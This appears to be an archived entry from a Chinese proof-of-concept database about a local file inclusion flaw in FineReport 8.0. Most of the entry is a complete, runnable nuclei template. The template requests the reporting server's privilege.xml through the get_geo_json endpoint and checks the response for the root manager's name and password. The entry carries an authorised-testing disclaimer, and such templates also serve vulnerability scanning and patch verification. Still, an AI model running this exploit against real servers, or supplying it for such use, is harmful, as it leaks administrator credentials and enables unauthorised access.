---
title: 'finereport-path-traversal: FineReport 8.0 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: 帆软
product: 帆软FineReport报表
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/finereport/finereport-path-traversal.yaml
biupoc_url: https://poc.biu.life/ti/-PbycSpm7_gMfWFVpGpWcIBbfTp8yU5vtQlwCmQkUHa9ZquI-TbNYcrQyINmVkr0g9xOK8MniBrxYV7lAGh7Us2YUnXMSNPnUQn7YcI5GiMKqA
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/finereport-path-traversal%20-1.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/finereport-path-traversal%20-2.yaml
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/finereport-path-traversal.yaml
- https://github.com/projectdiscovery/nuclei-templates/tree/main/http/vulnerabilities/finereport
- https://github.com/hanc00l/poc_map/blob/main/finereport-path-traversal.yaml
---

# finereport-path-traversal: FineReport 8.0 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-PbycSpm7_gMfWFVpGpWcIBbfTp8yU5vtQlwCmQkUHa9ZquI-TbNYcrQyINmVkr0g9xOK8MniBrxYV7lAGh7Us2YUnXMSNPnUQn7YcI5GiMKqA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：帆软FineReport报表
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FIneReport 8.0 is vulnerable to local file inclusion.

## PoC

```yaml
id: finereport-path-traversal

info:
  name: FineReport 8.0 - Local File Inclusion
  author: pikpikcu
  severity: high
  description: FIneReport  8.0 is vulnerable to local file inclusion.
  reference:
    - https://web.archive.org/web/20200506020241/http://foreversong.cn/archives/1378
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 2
  tags: finereport,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/WebReport/ReportServer?op=chart&cmd=get_geo_json&resourcepath=privilege.xml"
      - "{{BaseURL}}/report/ReportServer?op=chart&cmd=get_geo_json&resourcepath=privilege.xml"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<rootManagerName>"
          - "<rootManagerPassword>"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008c8366667fdb9a729130ecd4b61d4be97379ee2b5304c9b79030087b782649ac02202ef43dc96f9f70570ad5ff94773cbdbdb439cd61d8d7027a6685dceed09e45b6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_finereport-path-traversal-finereport-8-0-local-file-inclusion.yaml`](../../pocs/2025/2025_finereport-path-traversal-finereport-8-0-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/finereport/finereport-path-traversal.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/finereport-path-traversal%20-1.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/finereport-path-traversal%20-2.yaml
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/finereport-path-traversal.yaml
- https://github.com/projectdiscovery/nuclei-templates/tree/main/http/vulnerabilities/finereport
- https://github.com/hanc00l/poc_map/blob/main/finereport-path-traversal.yaml
